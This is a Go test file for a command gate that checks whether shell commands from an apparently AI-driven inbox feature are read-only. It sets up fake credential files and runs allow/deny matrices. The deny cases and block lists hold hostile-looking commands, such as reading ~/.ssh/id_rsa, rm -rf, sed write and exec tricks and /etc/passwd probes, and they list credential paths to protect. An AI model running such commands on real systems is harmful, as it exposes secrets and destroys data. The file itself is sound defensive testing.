package secgate

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/nwverse/persona/server/internal/identity"
	"github.com/nwverse/persona/server/internal/proto"
)

// inboxFakeHost builds a real temporary filesystem shaped like the node root's
// inboxReadOnlyFixture (a home with .ssh keys, shell rc files, a Persona state
// dir with hub.json, and a repo with credential files) and binds the same
// high-level path/credential policy the Node adapter supplies. It lets the
// secgate core be exercised as a pure unit without importing internal/node.
type inboxFakeHost struct {
	t    *testing.T
	home string
	dir  string
	repo string
}

func newInboxFakeHost(t *testing.T) *inboxFakeHost {
	t.Helper()
	home := t.TempDir()
	dir := filepath.Join(home, ".persona")
	assistantDir := filepath.Join(dir, "assistant")
	repo := filepath.Join(home, "repo")
	srcDir := filepath.Join(repo, "server", "internal", "node")
	for _, d := range []string{
		assistantDir, srcDir,
		filepath.Join(home, ".ssh"),
		filepath.Join(home, ".config", "gh"),
		filepath.Join(home, ".lark-cli"),
	} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	files := map[string]string{
		filepath.Join(repo, "a.txt"):                      "hello\nworld\n",
		filepath.Join(repo, "f"):                          "alpha\nbeta\n",
		filepath.Join(repo, "data.json"):                  `{"env":"dev","items":[{"name":"a"}]}`,
		filepath.Join(repo, ".env"):                       "SECRET=1\n",
		filepath.Join(dir, "hub.json"):                    `{"token":"tok"}`,
		filepath.Join(dir, "secret.key"):                  "top-secret\n",
		filepath.Join(home, ".ssh", "id_rsa"):             "PRIVATE KEY\n",
		filepath.Join(home, ".zshrc"):                     "export FOO=bar\n",
		filepath.Join(home, ".bash_history"):              "secret-cmd\n",
		filepath.Join(home, ".config", "gh", "hosts.yml"): "github.com:\n",
	}
	for path, data := range files {
		if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return &inboxFakeHost{t: t, home: home, dir: dir, repo: repo}
}

func (f *inboxFakeHost) path(elem ...string) string {
	return filepath.Join(append([]string{f.home}, elem...)...)
}

// host returns the strongly typed port bound to the fake filesystem.
func (f *inboxFakeHost) host() InboxBashHost {
	return InboxBashHost{
		home: f.home,
		dir:  f.dir,
		realPath: func(p string) (string, error) {
			rp, err := filepath.EvalSymlinks(p)
			if err != nil {
				return "", err
			}
			return rp, nil
		},
		resolveExisting:      fakeResolveExisting,
		secretPathDenied:     f.secretPathDenied,
		envManaged:           func(string) bool { return false },
		inspectSortArgs:      fakeInspectSortArgs,
		readGuarded:          func(p, _ string, home string, sd []string) bool { return fakeReadGuarded(p, home, sd) },
		searchCovers:         fakeSearchCovers,
		grepReadsCredentials: fakeGrepReadsCredentials,
		credentialName:       fakeCredentialName,
		joinUncleaned:        fakeJoinUncleaned,
		expandHomeUncleaned:  fakeExpandHome,
		literalTildePresent:  fakeLiteralTilde,
		originalAndResolved:  fakeOriginalAndResolved,
	}
}

func cleanVerdict() InboxGateVerdict {
	return NewInboxGateVerdict(true, true, nil)
}

func checkBash(t *testing.T, h InboxBashHost, cmd, cwd string, gates []proto.CommandGate, v InboxGateVerdict) bool {
	t.Helper()
	if cwd == "" {
		cwd = ""
	}
	return CheckInboxBash(h, cmd, cwd, cwd, gates, v)
}

// --- faithful copies of the small root policy predicates (test doubles) ---

func fakeCredentialName(name string) bool {
	n := strings.ToLower(name)
	switch {
	case n == ".env", strings.HasPrefix(n, ".env."), strings.HasSuffix(n, ".env"),
		strings.HasSuffix(n, ".cred"), strings.HasSuffix(n, ".creds"), strings.HasSuffix(n, ".pem"), strings.HasSuffix(n, ".key"),
		strings.HasSuffix(n, ".p12"), strings.HasSuffix(n, ".pfx"), strings.HasSuffix(n, ".keychain"), strings.HasSuffix(n, ".keychain-db"),
		strings.HasPrefix(n, "id_rsa"), strings.HasPrefix(n, "id_ed25519"), strings.HasPrefix(n, "id_ecdsa"),
		n == "hub.json", n == "credentials.json", n == "auth.json", n == "secrets.json", n == "admin.cred":
		return true
	}
	return false
}

var fakeCredentialHomeDirs = []string{".ssh", ".aws", ".gnupg", ".docker", ".kube", filepath.Join(".config", "gh"), filepath.Join(".config", "gcloud"), ".lark-cli"}

var fakeCredentialHomeFiles = []string{
	".netrc", ".npmrc", ".pypirc", ".git-credentials",
	filepath.Join(".claude", "settings.json"), filepath.Join(".claude", "settings.local.json"), filepath.Join(".claude", ".credentials.json"),
	".claude.json", filepath.Join(".codex", "auth.json"), filepath.Join(".codex", "config.toml"),
}

func fakeReadGuarded(path, home string, stateDirs []string) bool {
	if space := identity.SpaceAt(path); space != "" {
		return true
	}
	for _, d := range stateDirs {
		if d != "" && pathWithin(path, filepath.Clean(d)) {
			return true
		}
	}
	if home != "" {
		h := filepath.Clean(home)
		for _, d := range fakeCredentialHomeDirs {
			if pathWithin(path, filepath.Join(h, d)) {
				return true
			}
		}
		for _, cf := range fakeCredentialHomeFiles {
			if path == filepath.Join(h, cf) {
				return true
			}
		}
	}
	for _, part := range strings.Split(filepath.ToSlash(path), "/") {
		if strings.Contains(strings.ToLower(part), "launcher-settings") {
			return true
		}
	}
	return fakeCredentialName(filepath.Base(path))
}

func fakeSearchCovers(dir, home string, stateDirs []string) bool {
	var roots []string
	for _, d := range stateDirs {
		if d != "" {
			roots = append(roots, filepath.Clean(d))
		}
	}
	if home != "" {
		h := filepath.Clean(home)
		roots = append(roots, filepath.Join(h, ".claude"), filepath.Join(h, ".codex"))
		for _, d := range fakeCredentialHomeDirs {
			roots = append(roots, filepath.Join(h, d))
		}
		for _, cf := range fakeCredentialHomeFiles {
			roots = append(roots, filepath.Join(h, cf))
		}
	}
	for _, r := range roots {
		if pathWithin(r, dir) {
			return true
		}
	}
	return false
}

func fakeGrepReadsCredentials(dir string) bool {
	n, found := 0, false
	_ = filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
		if err != nil {
			return nil
		}
		n++
		if n > inboxContentScanLimit || fakeCredentialName(d.Name()) || d.IsDir() && p != dir && identity.SpaceOf(p) != "" {
			found = true
			return filepath.SkipAll
		}
		return nil
	})
	return found
}

// secretPathDenied is the test double for the Node mode-aware secret guard. It
// covers the same high-level sensitive locations the command matrices exercise;
// the nuanced mode/symlink policy is covered by the root integration tests.
func (f *inboxFakeHost) secretPathDenied(rawPath, baseCwd string, recursive bool) bool {
	if rawPath == "" {
		return false
	}
	expanded := fakeExpandHome(rawPath, f.home)
	cand := expanded
	if !filepath.IsAbs(cand) {
		if baseCwd == "" || !filepath.IsAbs(baseCwd) {
			return true
		}
		cand = fakeJoinUncleaned(baseCwd, expanded)
	}
	clean := filepath.Clean(cand)
	if fakeCredentialName(filepath.Base(clean)) {
		return true
	}
	if fakeReadGuarded(clean, f.home, []string{f.dir, identity.DataDir(f.home)}) {
		return true
	}
	// Resolve symlinks once for the double.
	if rp, err := filepath.EvalSymlinks(clean); err == nil {
		if fakeCredentialName(filepath.Base(rp)) || fakeReadGuarded(rp, f.home, []string{f.dir, identity.DataDir(f.home)}) {
			return true
		}
	}
	return false
}

func fakeJoinUncleaned(baseCwd, rel string) string {
	if baseCwd == "" {
		return rel
	}
	return strings.TrimRight(baseCwd, `/\`) + string(os.PathSeparator) + rel
}

func fakeExpandHome(p, home string) string {
	if home == "" {
		return p
	}
	if p == "~" {
		return home
	}
	if strings.HasPrefix(p, "~/") {
		return fakeJoinUncleaned(home, p[2:])
	}
	return p
}

func fakeLiteralTilde(baseCwd string) bool {
	if strings.TrimSpace(baseCwd) == "" || !filepath.IsAbs(baseCwd) {
		return true
	}
	_, err := os.Lstat(fakeJoinUncleaned(baseCwd, "~"))
	return !errors.Is(err, os.ErrNotExist)
}

func fakeOriginalAndResolved(path string) []string {
	path = filepath.Clean(path)
	paths := []string{path}
	current, suffix := path, []string{}
	for {
		resolved, err := filepath.EvalSymlinks(current)
		if err == nil {
			for i := len(suffix) - 1; i >= 0; i-- {
				resolved = filepath.Join(resolved, suffix[i])
			}
			if resolved != path {
				paths = append(paths, resolved)
			}
			return paths
		}
		parent := filepath.Dir(current)
		if parent == current {
			return paths
		}
		suffix = append(suffix, filepath.Base(current))
		current = parent
	}
}

func fakeResolveExisting(p string) string {
	current := filepath.Clean(p)
	for {
		if rp, err := filepath.EvalSymlinks(current); err == nil {
			return rp
		}
		parent := filepath.Dir(current)
		if parent == current {
			return current
		}
		current = parent
	}
}

func fakeInspectSortArgs(args []string) (writesFile, runsProgram bool) {
	for i, a := range args {
		switch {
		case a == "-o", a == "--output", strings.HasPrefix(a, "--output="):
			writesFile = true
		case a == "--compress-program", strings.HasPrefix(a, "--compress-program="):
			runsProgram = true
		case a == "-o" && i+1 < len(args):
			writesFile = true
		}
	}
	return writesFile, runsProgram
}

func TestInboxPureRegexes(t *testing.T) {
	if !inboxBareCmdRe.MatchString("git") || !inboxBareCmdRe.MatchString("rg") || !inboxBareCmdRe.MatchString("a-b_c.1") {
		t.Fatal("bare command regex rejected valid names")
	}
	for _, bad := range []string{"", "git status", "/usr/bin/git", "a/b", "-x", ".hidden"} {
		if inboxBareCmdRe.MatchString(bad) {
			t.Fatalf("bare command regex accepted %q", bad)
		}
	}
	if !inboxGitAtRevRe.MatchString("@") || !inboxGitAtRevRe.MatchString("@~1") ||
		!inboxGitAtRevRe.MatchString("@{u}") || !inboxGitAtRevRe.MatchString("@{upstream}") ||
		!inboxGitAtRevRe.MatchString("@{push}") || !inboxGitAtRevRe.MatchString("@{10}") ||
		!inboxGitAtRevRe.MatchString("@^3") {
		t.Fatal("git @ revision regex missed valid shorthand")
	}
	for _, bad := range []string{"@paths.list", "@/etc/passwd", "@{10:00}", "HEAD", "@@"} {
		if inboxGitAtRevRe.MatchString(bad) {
			t.Fatalf("git @ revision regex accepted %q", bad)
		}
	}
	if !inboxTruncatedNoteRe.MatchString("status\n…（已截断，共 9999 字节）") {
		t.Fatal("truncation note regex missed the canonical note")
	}
	if inboxTruncatedNoteRe.MatchString("status\n…（已截断，共 字节）") {
		t.Fatal("truncation note regex accepted a malformed note")
	}
	if !inboxTimeoutArgRe.MatchString("10") || !inboxTimeoutArgRe.MatchString("5s") ||
		!inboxTimeoutArgRe.MatchString("1.5m") || !inboxTimeoutArgRe.MatchString("2h") {
		t.Fatal("timeout arg regex missed valid values")
	}
	if inboxTimeoutArgRe.MatchString("10x") {
		t.Fatal("timeout arg regex accepted bad suffix")
	}
}

func TestInboxHelpOrVersionAllowlist(t *testing.T) {
	allow := [][]string{
		{"git", "diff", "--help"},
		{"rg", "--version"},
		{"jq", "--help"},
		{"cat", "--help"},
		{"ls", "-h"},
		{"go", "doc", "--help"},
		{"lark-cli", "im", "+chat-search", "--help"},
		{"personad", "hub", "--version"},
	}
	for _, w := range allow {
		if !InboxHelpOrVersionAllowed(w, nil) {
			t.Errorf("help/version allowed-list rejected %v", w)
		}
	}
	deny := [][]string{
		{"custom_cli", "--help"},
		{"python3", "--help"},
		{"curl", "--help"},
		{"rm", "--help"},
		{"cat", ".env", "--help"},
		{"rg", "secret", "--help"},
		{"git", "s.py", "--help"},
		{"git", "a/b", "--help"},
		{"lark-cli", "foo.bar", "--help"},
		{"xcrun", "python3", "s.py", "--help"},
		{"git", "--help", "extra"},
	}
	for _, w := range deny {
		if InboxHelpOrVersionAllowed(w, nil) {
			t.Errorf("help/version allowlist accepted %v", w)
		}
	}
}

func TestInboxUnwrapCommandWrappers(t *testing.T) {
	inner, lookup, ok := inboxUnwrapCommandWrappers([]string{"timeout", "5s", "git", "status"})
	if !ok || lookup || len(inner) != 2 || inner[0] != "git" {
		t.Fatalf("timeout unwrap = %v lookup=%v ok=%v", inner, lookup, ok)
	}
	inner, lookup, ok = inboxUnwrapCommandWrappers([]string{"command", "-v", "git"})
	if !ok || !lookup || inner != nil {
		t.Fatalf("command -v unwrap = %v lookup=%v ok=%v, want nil inner lookup", inner, lookup, ok)
	}
	if _, _, ok := inboxUnwrapCommandWrappers([]string{"command", "-pv", "git"}); ok {
		t.Fatal("combined -pv lookup flag must be rejected")
	}
	inner, lookup, ok = inboxUnwrapCommandWrappers([]string{"command", "rm", "-rf", "/tmp/x"})
	if !ok || lookup || len(inner) != 3 || inner[0] != "rm" {
		t.Fatalf("command rm unwrap = %v lookup=%v ok=%v; structural unwrap must succeed and let Layer 2 reject rm", inner, lookup, ok)
	}
	// The end-to-end classifier must still deny the wrapped mutation.
	f := newInboxFakeHost(t)
	if CheckInboxBash(f.host(), "command rm -rf /tmp/x", f.repo, f.repo, nil, cleanVerdict()) {
		t.Fatal("command rm -rf must be denied by the classifier")
	}
}

func TestInboxJqEnvOrImportScanner(t *testing.T) {
	allowed := []string{
		`.items[] | select(.type == "env")`,
		`.["env"]`, `.env`, `.items[0].env`, `.v1.env`,
		`{env: .env, count: (.items | length)}`, `{env}`, `{name, env}`,
		`{import: .env}`, `select(.env != "import \"foo\"")`,
		`select(.env == $env)`, `"\($env)-\("env")"`, `"\({env: .env})"`,
	}
	for _, f := range allowed {
		if inboxJqFilterUsesEnvOrImport(f) {
			t.Errorf("benign jq filter flagged as env/import: %q", f)
		}
	}
	rejected := []string{
		`env`, `env.HOME`, `$ENV`, `$ENV.HOME`, `{$ENV}`, `{a: env}`,
		`{(env): 1}`, `.[env:2]`, `"\(env.HOME)"`, `"\($ENV.HOME)"`,
		`import "mod" as m; .`, `include "mod"; .`,
		"# comment\nenv", `0env`, `..env`, `"env`, "# comment\renv",
	}
	for _, f := range rejected {
		if !inboxJqFilterUsesEnvOrImport(f) {
			t.Errorf("unsafe jq filter missed env/import: %q", f)
		}
	}
}

func TestInboxGitLexicalPredicates(t *testing.T) {
	if !inboxHasPathTraversalSegment("../.env") || !inboxHasPathTraversalSegment("a/../../b") {
		t.Fatal("traversal segment missed")
	}
	if !inboxHasPathTraversalSegment("..") {
		t.Fatal("bare .. must be a traversal segment")
	}
	if inboxHasPathTraversalSegment("a/b/c") {
		t.Fatal("plain path segments are not traversal")
	}
	if inboxHasPathTraversalSegment("a/.../b") {
		t.Fatal("... is not a parent segment")
	}
	// inboxStripGitRevSuffix only peels ~/^ and @{...} revision suffixes; :path and ..
	// ranges are parsed by the operand guard instead.
	cases := map[string]string{
		"HEAD~3": "HEAD", "HEAD~1": "HEAD", "HEAD^": "HEAD",
		"@~1": "@", "HEAD@{u}": "HEAD", "HEAD@{1}": "HEAD", "HEAD@{10:00}": "HEAD",
		"@{u}": "@{u}", "HEAD:README.md": "HEAD:README.md", "main..HEAD": "main..HEAD",
	}
	for in, want := range cases {
		if got := inboxStripGitRevSuffix(in); got != want {
			t.Errorf("stripRevSuffix(%q)=%q want %q", in, got, want)
		}
	}
}

func TestInboxExtraForbiddenReadPath(t *testing.T) {
	f := newInboxFakeHost(t)
	b := &inboxBash{h: f.host()}
	if !b.isInboxExtraForbiddenReadPath("/proc/self/environ", f.home, false) {
		t.Fatal("/proc must be forbidden")
	}
	if !b.isInboxExtraForbiddenReadPath("/sys/kernel/notes", f.home, false) {
		t.Fatal("/sys must be forbidden")
	}
	if !b.isInboxExtraForbiddenReadPath("/dev/urandom", f.home, false) {
		t.Fatal("/dev/urandom must be forbidden")
	}
	if b.isInboxExtraForbiddenReadPath("/dev/null", f.home, false) {
		t.Fatal("/dev/null is the allowed sink")
	}
	if !b.isInboxExtraForbiddenReadPath(f.path(".zshrc"), f.home, false) {
		t.Fatal("~/.zshrc must be forbidden")
	}
	if !b.isInboxExtraForbiddenReadPath(f.path(".config", "gh", "hosts.yml"), f.home, false) {
		t.Fatal("~/.config tree must be forbidden")
	}
	if b.isInboxExtraForbiddenReadPath(f.path("repo", "a.txt"), f.home, false) {
		t.Fatal("a repo file must not be extra-forbidden")
	}
}

func TestInboxLayer0Preconditions(t *testing.T) {
	f := newInboxFakeHost(t)
	h := f.host()
	ok := cleanVerdict()
	if CheckInboxBash(h, "git status", f.repo, f.repo, nil, InboxGateVerdict{}) {
		t.Fatal("empty verdict must fail closed")
	}
	if CheckInboxBash(h, "git status", f.repo, f.repo, nil, NewInboxGateVerdict(true, false, nil)) {
		t.Fatal("AllCallsReadOnlyAllowed=false must fail closed")
	}
	if CheckInboxBash(h, "", f.repo, f.repo, nil, ok) {
		t.Fatal("empty command must fail")
	}
	if CheckInboxBash(h, strings.Repeat("a", InboxReadOnlyMaxBytes+1), f.repo, f.repo, nil, ok) {
		t.Fatal("oversized command must fail")
	}
	if CheckInboxBash(h, "git status\n…（已截断，共 9999 字节）", f.repo, f.repo, nil, ok) {
		t.Fatal("truncated command note must fail")
	}
	// More than 16 commands fails the AST count bound.
	many := strings.Repeat("pwd && ", inboxReadOnlyMaxCmds+1) + "pwd"
	if CheckInboxBash(h, many, f.repo, f.repo, nil, ok) {
		t.Fatal("more than 16 commands must fail")
	}
	// A parse error fails closed.
	if CheckInboxBash(h, "if then", f.repo, f.repo, nil, ok) {
		t.Fatal("unparseable command must fail")
	}
}

type inboxMatrixCase struct {
	name string
	cmd  string
	cwd  string
}

// runInboxMatrix asserts every allowed command is accepted and every rejected
// command is refused by the core with a clean verdict.
func runInboxMatrix(t *testing.T, f *inboxFakeHost, allowed, rejected []inboxMatrixCase) {
	t.Helper()
	h := f.host()
	ok := cleanVerdict()
	for _, tc := range allowed {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			cwd := tc.cwd
			if cwd == "" {
				cwd = f.repo
			}
			if !CheckInboxBash(h, tc.cmd, cwd, cwd, nil, ok) {
				t.Fatalf("read-only cmd %q was rejected", tc.cmd)
			}
		})
	}
	for _, tc := range rejected {
		t.Run("reject/"+tc.name, func(t *testing.T) {
			cwd := tc.cwd
			if cwd == "" {
				cwd = f.repo
			}
			if CheckInboxBash(h, tc.cmd, cwd, cwd, nil, ok) {
				t.Fatalf("unsafe cmd %q was allowed", tc.cmd)
			}
		})
	}
}

func TestInboxMatrixEchoChecksumExpandDevNull(t *testing.T) {
	f := newInboxFakeHost(t)
	clean := filepath.ToSlash(f.path("clean_echo"))
	if err := os.MkdirAll(clean, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(clean, "README.md"), []byte("hello\tworld\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	allowed := []inboxMatrixCase{
		{"echo plain", "echo hello", clean},
		{"echo -n banner && git status", `echo -n "=== status ===" && git status`, clean},
		{"echo piped wc", `echo "a b c" | wc -w`, clean},
		{"grep fallback || true", "grep -q needle README.md || true", clean},
		{"bare false", "false", clean},
		{"echo --help", "echo --help", clean},
		{"sha1sum file", "sha1sum README.md", clean},
		{"sha1sum binary tag", "sha1sum -b --tag README.md", clean},
		{"sha512sum file", "sha512sum README.md", clean},
		{"sha512sum zero", "sha512sum -z --text README.md", clean},
		{"sha1sum --version", "sha1sum --version", clean},
		{"sha512sum --help", "sha512sum --help", clean},
		{"expand file", "expand README.md", clean},
		{"expand -i -t 4", "expand -i -t 4 README.md", clean},
		{"expand --tabs=2", "expand --initial --tabs=2 README.md", clean},
		{"unexpand file", "unexpand README.md", clean},
		{"unexpand -a -t 4", "unexpand -a -t 4 README.md", clean},
		{"unexpand --first-only --tabs 4", "unexpand --first-only --tabs 4 README.md", clean},
		{"expand piped", "cat README.md | expand -t 4", clean},
		{"expand --help", "expand --help", clean},
		{"unexpand --version", "unexpand --version", clean},
		{"stdout append /dev/null", "echo ok >>/dev/null", clean},
		{"fd1 append /dev/null", "echo ok 1>>/dev/null", clean},
		{"stderr append /dev/null", "ls 2>>/dev/null", clean},
		{"stdout clobber /dev/null", "echo ok >|/dev/null", clean},
		{"stderr clobber /dev/null", "ls 2>|/dev/null", clean},
		{"all append /dev/null", "ls &>>/dev/null", clean},
	}
	rejected := []inboxMatrixCase{
		{"echo param expansion", "echo $HOME", clean},
		{"echo cmd subst", "echo $(id)", clean},
		{"echo glob", "echo *", clean},
		{"echo redirect file", "echo hi > out.txt", clean},
		{"echo append file", "echo hi >> out.txt", clean},
		{"echo clobber file", "echo hi >| out.txt", clean},
		{"echo all append file", "echo hi &>> out.txt", clean},
		{"fd3 append /dev/null", "echo hi 3>>/dev/null", clean},
		{"fd3 clobber /dev/null", "echo hi 3>|/dev/null", clean},
		{"true extra", "true extra", clean},
		{"false extra", "false extra", clean},
		{"sha1sum -c", "sha1sum -c sums.txt", clean},
		{"sha1sum --check", "sha1sum --check sums.txt", clean},
		{"sha512sum -c", "sha512sum -c sums.txt", clean},
		{"sha512sum --check", "sha512sum --check sums.txt", clean},
		{"sha1sum secret", "sha1sum .env", clean},
		{"sha512sum ssh", "sha512sum ~/.ssh/id_rsa", clean},
		{"expand missing -t", "expand -t", clean},
		{"expand missing --tabs", "expand --tabs", clean},
		{"expand unknown", "expand --unknown README.md", clean},
		{"expand secret", "expand .env", clean},
		{"unexpand ssh", "unexpand ~/.ssh/id_rsa", clean},
		{"unexpand inline bool", "unexpand --all=1 README.md", clean},
	}
	runInboxMatrix(t, f, allowed, rejected)
}

func TestInboxMatrixSedUnbufferedAndScripts(t *testing.T) {
	f := newInboxFakeHost(t)
	clean := filepath.ToSlash(f.path("clean_sed"))
	if err := os.MkdirAll(clean, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(clean, "README.md"), []byte("hello world\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	allowed := []inboxMatrixCase{
		{"sed -u", "sed -u 's/hello/hi/g' README.md", clean},
		{"sed -nu", "sed -nu '1,5p' README.md", clean},
		{"sed --unbuffered", "sed --unbuffered 's/hello/hi/g' README.md", clean},
		{"sed -u piped", "cat README.md | sed -u -n '1p'", clean},
		{"sed range", "sed -n '1,20p' README.md", clean},
		{"sed regex range", "sed -n '/error/,/end/p' README.md", clean},
		{"sed bracket + multi -e", "sed -n -e 's/[[:space:]]\\+/ /g' -e '1,10{s/a/b/g;p}' README.md", clean},
		{"sed alt delimiter", `sed -n '\#https://example.com#p' README.md`, clean},
		{"sed join labels", `sed ':a;N;$!ba;s/\n/ /g' README.md`, clean},
		{"sed hash comment", "sed -n '# extract header\n1,10p' README.md", clean},
	}
	rejected := []inboxMatrixCase{
		{"sed -ui in-place", "sed -ui 's/a/b/' README.md", clean},
		{"sed --unbuffered=1", "sed --unbuffered=1 's/a/b/' README.md", clean},
		{"sed -u exec e", "sed -u 's/a/b/e' README.md", clean},
		{"sed -u secret", "sed -u '1,5p' ~/.ssh/id_rsa", clean},
		{"sed flag after operand", "sed '1,5p' README.md -u", clean},
		{"sed -i short", "sed -i 's/a/b/' README.md", clean},
		{"sed --in-place", "sed --in-place 's/a/b/' README.md", clean},
		{"sed script file", "sed -f README.md README.md", clean},
		{"sed w", "sed -n '1w /tmp/x' README.md", clean},
		{"sed e", "sed '1e id' README.md", clean},
		{"sed s e flag", "sed 's/a/b/e' README.md", clean},
		{"sed s w flag", "sed 's/a/b/w /tmp/x' README.md", clean},
		{"sed r ssh", "sed '1r " + f.path(".ssh", "id_rsa") + "' README.md", clean},
		{"sed hash hiding write", "sed '#/\ns|.*|x|w /tmp/x\n#/' README.md", clean},
		{"sed bracket desync write", "sed '/[/]/w /tmp/x\n#/' README.md", clean},
		{"sed malformed class", "sed 's|[[:]|x|w /tmp/pwn:]]|y|' README.md", clean},
		{"sed branch label desync", "sed 't /; w /tmp/x; : /' README.md", clean},
		{"sed positional before -e", "sed p -e p", clean},
		{"sed -e after file", "sed -e p README.md -e p", clean},
		{"sed -n after script", "sed p -n", clean},
	}
	runInboxMatrix(t, f, allowed, rejected)
}

func TestInboxMatrixGitAtRefCommandNegation(t *testing.T) {
	f := newInboxFakeHost(t)
	clean := filepath.ToSlash(f.path("clean_git_at"))
	if err := os.MkdirAll(clean, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(clean, "README.md"), []byte("hello\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	allowed := []inboxMatrixCase{
		{"git log @", "git log -1 @", clean},
		{"git show @~1", "git show @~1", clean},
		{"git diff @~1..@", "git diff @~1..@", clean},
		{"git rev-parse @", "git rev-parse @", clean},
		{"git rev-parse @{u}", "git rev-parse --abbrev-ref '@{u}'", clean},
		{"git rev-list @{upstream}", "git rev-list --count '@{upstream}..HEAD'", clean},
		{"git log @{push}", "git log --oneline '@{push}..@'", clean},
		{"git show @:README.md", "git show '@:README.md'", clean},
		{"git show @~1:README.md", "git show '@~1:README.md'", clean},
		{"git log negated @", "git log --oneline HEAD ^@~3", clean},
		{"git log parity flags", "git log --author-date-order --left-only --parents --full-history --no-abbrev --no-notes -n 5", clean},
		{"git log max/min parents", "git log --max-parents 1 --min-parents=1 --right-only --notes -n 5", clean},
		{"git diff histogram", "git diff --diff-algorithm=histogram --minimal --renames HEAD~1 HEAD", clean},
		{"git diff patience", "git diff --diff-algorithm patience --ignore-space-at-eol --ignore-submodules=dirty HEAD~1 HEAD", clean},
		{"git diff -I/-R", "git diff -R -I '^//' --ignore-matching-lines='^#' --color-words HEAD~1 HEAD", clean},
		{"git diff stat widths", "git diff --stat --stat-width=120 --stat-name-width 80 --stat-graph-width=20 --stat-count=50 HEAD~1 HEAD", clean},
		{"git show notes", "git show -R --notes --children --dense --sparse HEAD", clean},
		{"command git status", "command git status", clean},
		{"command -- ls", "command -- ls -la", clean},
		{"command -p rg", "command -p rg hello", clean},
		{"command -p -- cat", "command -p -- cat README.md", clean},
		{"timeout command", "timeout 5s command git status", clean},
		{"command timeout", "command timeout 5s git status", clean},
		{"command -v git", "command -v git", clean},
		{"command -V", "command -V git rg", clean},
		{"negated grep", "! grep -q missing README.md", clean},
		{"negated git diff", "! git diff --quiet", clean},
		{"negated && echo", "! grep -q missing README.md && echo absent", clean},
	}
	rejected := []inboxMatrixCase{
		{"git show @:.env", "git show '@:.env'", clean},
		{"git show @~1:.env", "git show '@~1:.env'", clean},
		{"git show @:ssh", "git show '@:~/.ssh/id_rsa'", clean},
		{"git log @paths.list", "git log @paths.list", clean},
		{"git log @/etc", "git log @/etc/passwd", clean},
		{"git show @{10:00}:.env", "git show '@{10:00}:.env'", clean},
		{"cat @file", "cat @README.md", clean},
		{"strings @list", "strings @paths.list", clean},
		{"git diff bad algorithm", "git diff --diff-algorithm=custom HEAD~1 HEAD", clean},
		{"git diff algorithm missing", "git diff --diff-algorithm", clean},
		{"git log max-parents nonnum", "git log --max-parents=abc", clean},
		{"git diff stat-width nonnum", "git diff --stat-width=abc", clean},
		{"git diff ignore missing", "git diff --ignore-matching-lines", clean},
		{"shortlog -R", "git shortlog -R", clean},
		{"shortlog -I", "git shortlog -I foo", clean},
		{"diff minimal inline", "git diff --minimal=1 HEAD", clean},
		{"command rm", "command rm -rf README.md", clean},
		{"command git push", "command git push", clean},
		{"command unknown flag", "command -x ls", clean},
		{"command empty", "command --", clean},
		{"command -v secret", "command -v ~/.ssh/id_rsa", clean},
		{"command -v missing", "command -v", clean},
		{"command -pv", "command -pv git", clean},
		{"command cat secret", "command cat ~/.ssh/id_rsa", clean},
		{"negated rm", "! rm README.md", clean},
		{"negated secret grep", "! grep -q token ~/.ssh/id_rsa", clean},
	}
	runInboxMatrix(t, f, allowed, rejected)
}

func TestInboxMatrixGitShortlogVersion(t *testing.T) {
	f := newInboxFakeHost(t)
	clean := f.path("clean_shortlog")
	if err := os.MkdirAll(clean, 0o755); err != nil {
		t.Fatal(err)
	}
	allowed := []inboxMatrixCase{
		{"shortlog -sn", "git shortlog -sn", clean},
		{"shortlog -sne", "git shortlog -sne HEAD", clean},
		{"shortlog range", "git shortlog -ns HEAD~5..HEAD", clean},
		{"shortlog -s -n", "git shortlog -s -n", clean},
		{"shortlog committer", "git shortlog -s --committer", clean},
		{"shortlog committer -sn", "git shortlog --committer -sn HEAD", clean},
		{"shortlog no-numbered", "git shortlog --no-numbered --no-committer -s", clean},
		{"shortlog group", "git shortlog --group=committer --group trailer:Signed-off-by -s HEAD", clean},
		{"shortlog -w", "git shortlog -w80,6,9", clean},
		{"git version", "git version", clean},
		{"git version build", "git version --build-options", clean},
		{"git -v", "git -v", clean},
		{"git --no-pager -v", "git --no-pager -v", clean},
		{"git global flags", "git --no-advice --no-replace-objects --no-literal-pathspecs --no-lazy-fetch status -s", clean},
	}
	rejected := []inboxMatrixCase{
		{"committer inline value", "git shortlog --committer=Alice", clean},
		{"committer then output", "git shortlog --committer --output=/tmp/out", clean},
		{"committer secret", "git shortlog --committer .env", clean},
		{"sn secret", "git shortlog -sn -- .env", clean},
		{"log -n missing", "git log -n", clean},
		{"log -ne nonnum", "git log -ne HEAD", clean},
		{"log group scoped", "git log --group=author", clean},
		{"log no-numbered scoped", "git log --no-numbered", clean},
		{"version extra", "git version --extra", clean},
		{"git -v trailing", "git -v status", clean},
	}
	runInboxMatrix(t, f, allowed, rejected)
}

func TestInboxMatrixGitTagBranchInspect(t *testing.T) {
	f := newInboxFakeHost(t)
	clean := f.path("clean_tag_branch")
	if err := os.MkdirAll(clean, 0o755); err != nil {
		t.Fatal(err)
	}
	allowed := []inboxMatrixCase{
		{"tag bare", "git tag", clean},
		{"tag sort", "git tag --sort=-v:refname", clean},
		{"tag format", "git tag --format='%(refname:short)'", clean},
		{"tag omit-empty", "git tag --omit-empty -l 'v*'", clean},
		{"tag -n", "git tag -n", clean},
		{"tag -n5 pattern", "git tag -n5 'v1.*'", clean},
		{"tag merged", "git tag --merged", clean},
		{"tag merged main", "git tag --merged main", clean},
		{"tag no-merged", "git tag --no-merged main", clean},
		{"tag contains", "git tag --contains", clean},
		{"tag contains HEAD", "git tag --contains HEAD", clean},
		{"tag no-contains", "git tag --no-contains HEAD", clean},
		{"tag points-at", "git tag --points-at HEAD", clean},
		{"tag -l --", "git tag -l -- v1.0", clean},
		{"branch -q", "git branch -q", clean},
		{"branch quiet -a", "git branch --quiet -a", clean},
		{"branch merged", "git branch --merged main", clean},
